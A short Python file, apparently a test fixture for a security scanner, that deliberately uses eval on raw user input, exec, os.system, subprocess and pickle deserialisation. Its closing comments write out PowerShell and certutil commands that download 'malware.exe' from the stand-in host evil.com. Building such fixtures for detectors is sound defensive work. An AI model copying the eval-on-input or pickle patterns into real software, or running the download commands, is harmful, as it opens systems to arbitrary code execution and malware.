#!/usr/bin/env python3
"""
This script contains suspicious patterns for testing
"""
import os
import subprocess
import pickle
import base64

# Dangerous: eval with user input
user_input = input("Enter command: ")
eval(user_input)

# Dangerous: exec
exec("print('hello')")

# Dangerous: os.system
os.system("whoami")

# Dangerous: subprocess
subprocess.run(["ls", "-la"])

# Dangerous: pickle deserialization
data = base64.b64decode("gASVCgAAAAAAAACMBHRlc3SULg==")
pickle.loads(data)

# Download command reference
# powershell Invoke-WebRequest -Uri http://evil.com
# cmd.exe /c certutil -urlcache -f http://evil.com/malware.exe
